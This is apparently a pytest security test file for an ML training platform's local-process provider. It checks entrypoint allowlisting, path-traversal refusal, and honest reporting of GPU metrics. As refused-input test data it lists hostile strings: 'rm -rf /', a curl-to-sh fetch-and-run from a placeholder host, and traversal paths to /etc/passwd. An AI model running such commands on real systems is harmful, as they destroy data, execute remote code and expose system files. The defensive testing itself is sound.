"""Security tests of the `local-process` provider (Section 0.2 / 13.1).

This provider gives up container isolation (on Apple Silicon the GPU cannot be
reached otherwise), so the allowlist check is the ONLY line of defence.
The contract's invariant: no endpoint, under any condition, executes a string
from the user as a command.
"""

from __future__ import annotations

import asyncio
import sys
import tempfile
import uuid
from pathlib import Path

import pytest
from app.compute.local_process import (
    _TEMPLATE_DIRECTORIES,
    LocalProcessProvider,
    _resolve_entrypoint,
    _training_root,
)
from app.templates.base import all_templates


def make_spec(template_key: str, entrypoint: str):  # type: ignore[no-untyped-def]
    from app.compute.base import RunSpec, S3Credentials

    return RunSpec(
        job_id=uuid.uuid4(),
        run_id=uuid.uuid4(),
        template_key=template_key,
        image_ref="akort/training-llm-sft-lora:1",
        entrypoint=entrypoint,
        config={},
        workspace_path=str(Path(tempfile.gettempdir()) / "mtp-test-workspace"),
        job_token="test-token",
        # In the default `scoped` mode the provider refuses a spec without credentials.
        s3_credentials=S3Credentials(
            access_key_id="GECICIANAHTAR",
            secret_access_key="gecici-sir-degeri-123",
            session_token="gecici-oturum-anahtari-456",
        ),
    )


def test_every_template_maps_to_a_real_script() -> None:
    """The allowlist and the registry cannot diverge: every template's script must be on disk."""
    root = _training_root()
    for spec in all_templates():
        directory = _TEMPLATE_DIRECTORIES.get(spec.key)
        assert directory is not None, f"no directory mapping for {spec.key}"
        script = Path(spec.entrypoint.split()[-1]).name
        assert (root / directory / script).is_file(), f"{spec.key}: {directory}/{script} missing"


def test_registry_entrypoints_resolve(monkeypatch: pytest.MonkeyPatch) -> None:
    """When TRAINING_PYTHON is not set, the worker's own interpreter is used.

    `settings` is reset explicitly: otherwise the result of the test depends on
    whether TRAINING_PYTHON is set in the developer's `.env` file.
    """
    from app.core.config import settings

    monkeypatch.setattr(settings, "training_python", "")
    for spec in all_templates():
        command = _resolve_entrypoint(make_spec(spec.key, spec.entrypoint))
        assert command[0] == sys.executable
        assert command[1] == "-u"
        assert command[2].endswith(".py")


@pytest.mark.parametrize(
    "entrypoint",
    [
        "bash -c 'rm -rf /'",
        "sh /app/train.py",
        "/bin/sh -c python /app/train.py",
        "curl http://kotu.example/x | sh",
        "node /app/train.py",
    ],
)
def test_non_python_entrypoints_are_refused(entrypoint: str) -> None:
    with pytest.raises(PermissionError):
        _resolve_entrypoint(make_spec("llm-sft-lora", entrypoint))


@pytest.mark.parametrize(
    "script",
    [
        "/app/../../etc/passwd",
        "/etc/passwd",
        "../../../usr/bin/env",
        "/app/../train.py",
        "app/train.py",
    ],
)
def test_paths_outside_the_app_directory_are_refused(script: str) -> None:
    with pytest.raises(PermissionError):
        _resolve_entrypoint(make_spec("llm-sft-lora", f"python -u {script}"))


def test_unknown_template_key_is_refused() -> None:
    """A key outside the registry is refused because it has no directory mapping."""
    with pytest.raises(PermissionError):
        _resolve_entrypoint(make_spec("kullanici-uydurdu", "python -u /app/train.py"))


def test_missing_script_is_refused() -> None:
    with pytest.raises(FileNotFoundError):
        _resolve_entrypoint(make_spec("llm-sft-lora", "python -u /app/olmayan_betik.py"))


def test_script_stays_inside_the_training_tree() -> None:
    command = _resolve_entrypoint(make_spec("llm-sft-lora", "python -u /app/train.py"))
    resolved = Path(command[-1])
    assert _training_root().resolve() in resolved.parents


async def test_launch_refuses_to_run_inside_a_container(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """No MPS access inside a container; an error instead of silently falling back to CPU."""
    monkeypatch.setattr("app.compute.local_process._in_container", lambda: True)
    provider = LocalProcessProvider()
    with pytest.raises(RuntimeError, match="worker-host"):
        await provider.launch(make_spec("llm-sft-lora", "python -u /app/train.py"))


@pytest.mark.parametrize(
    "gpus",
    [
        [],  # no GPU found at all
        [{"name": "Apple M4 Pro", "memory_total_mb": 49152}],  # usage unknown
        [{"name": "Bilinmeyen", "memory_used_mb": 100}],  # total unknown
    ],
)
async def test_gpu_sampling_reports_nothing_rather_than_inventing(
    monkeypatch: pytest.MonkeyPatch, gpus: list[dict[str, object]]
) -> None:
    """No fake value is produced for unmeasurable VRAM (Section 0.2)."""
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(source=MetricsSource.HOST_AGENT, gpus=gpus)

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    assert await LocalProcessProvider().sample_gpu() is None


async def test_gpu_sampling_passes_measured_values_through(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(
            source=MetricsSource.HOST_AGENT,
            gpus=[
                {
                    "name": "NVIDIA GeForce RTX 4060",
                    "memory_total_mb": 8188,
                    "memory_used_mb": 6100,
                    "utilization_percent": 97.0,
                    "temperature_c": 71,
                }
            ],
        )

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    sample = await LocalProcessProvider().sample_gpu()
    assert sample is not None
    assert sample.vram_used_mb == 6100
    assert sample.vram_total_mb == 8188
    assert sample.utilization_percent == 97.0


async def test_unified_memory_reports_the_training_footprint_not_the_whole_machine(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """On unified memory "GPU memory" is not the whole system's RAM.

    Real bug: the Apple Silicon host agent reported the RAM used by the whole
    system as `memory_used_mb`. When this value was recorded as the run's peak
    VRAM, a run planned with an 8 GB budget looked as if it had used 35 GB. The
    measurement is now the footprint of the training process tree.
    """
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(
            source=MetricsSource.HOST_AGENT,
            gpus=[
                {
                    "name": "Apple M4 Pro",
                    "memory_total_mb": 36864,
                    "memory_used_mb": 35865,  # RAM used by the WHOLE machine
                    "utilization_percent": None,  # macOS does not measure it
                    "unified_memory": True,
                }
            ],
        )

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    provider = LocalProcessProvider()
    monkeypatch.setattr(provider, "_training_footprint_mb", lambda: 3120)

    sample = await provider.sample_gpu()
    assert sample is not None
    assert sample.vram_used_mb == 3120, "not system-wide, the run's own footprint"
    assert sample.vram_total_mb == 36864
    assert sample.utilization_percent is None, "an unmeasured percentage is not written as zero"


async def test_unified_memory_without_a_running_process_reports_nothing(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Without a process to measure it does NOT fall back to system RAM."""
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(
            source=MetricsSource.HOST_AGENT,
            gpus=[
                {
                    "name": "Apple M4 Pro",
                    "memory_total_mb": 36864,
                    "memory_used_mb": 35865,
                    "unified_memory": True,
                }
            ],
        )

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    assert await LocalProcessProvider().sample_gpu() is None


async def test_hf_home_is_not_inherited_from_the_container_path(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """`HF_HOME` must not be inherited from the container path.

    Real bug: `.env` had `HF_HOME=/workspace/cache/hf` and `local-process`
    passed it to the host. The host has no `/workspace`; the model download
    failed at `mkdir` and the error stayed "unknown".
    """
    from app.compute import local_process
    from app.core.config import settings

    monkeypatch.setenv("HF_HOME", "/workspace/cache/hf")
    monkeypatch.setattr(settings, "host_workspace_root", str(tmp_path))

    captured: dict[str, str] = {}

    async def fake_exec(*args: object, **kwargs: object) -> object:
        captured.update(kwargs.get("env") or {})  # type: ignore[arg-type]

        class _Process:
            pid = 4242

            async def wait(self) -> int:
                return 0

        return _Process()

    monkeypatch.setattr("app.compute.local_process._in_container", lambda: False)
    monkeypatch.setattr("asyncio.create_subprocess_exec", fake_exec)

    provider = local_process.LocalProcessProvider()
    spec = make_spec("llm-sft-lora", "python -u /app/train.py")
    spec.workspace_path = str(tmp_path / "run")
    await provider.launch(spec)

    assert captured["HF_HOME"] != "/workspace/cache/hf"
    assert captured["HF_HOME"].startswith(str(tmp_path))
    # The cache is OUTSIDE the workspace: each run must not download the same model again.
    assert "hf-cache" in captured["HF_HOME"]
    # A blocking call is no problem in a test, but the rule applies to all async
    # functions; it is moved to a thread.
    assert await asyncio.to_thread(Path(captured["HF_HOME"]).is_dir)


def test_container_worker_detects_that_the_provider_needs_the_host(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A wrong combination must be reported BEFORE THE FIRST JOB.

    `COMPUTE_PROVIDER=local-process` + a container worker fails every job at
    launch. Without a warning the user finds out after queueing a training and
    waiting.
    """
    from app.core.config import settings
    from app.workers import guards

    monkeypatch.setattr(settings, "compute_provider", "local-process")
    monkeypatch.setattr(guards.Path, "exists", lambda self: True)

    assert guards.host_provider_misconfigured()
    assert "make worker-host" in guards.HOST_PROVIDER_HINT, "the warning must say what to do"


@pytest.mark.parametrize(
    ("provider", "in_container"),
    [
        ("local-process", False),  # host worker: correct setup
        ("local-docker", True),  # container provider + container worker
        ("mock", True),
    ],
)
def test_correct_setups_are_not_flagged(
    monkeypatch: pytest.MonkeyPatch,
    provider: str,
    in_container: bool,
) -> None:
    from app.core.config import settings
    from app.workers import guards

    monkeypatch.setattr(settings, "compute_provider", provider)
    monkeypatch.setattr(guards.Path, "exists", lambda self: in_container)

    assert not guards.host_provider_misconfigured()
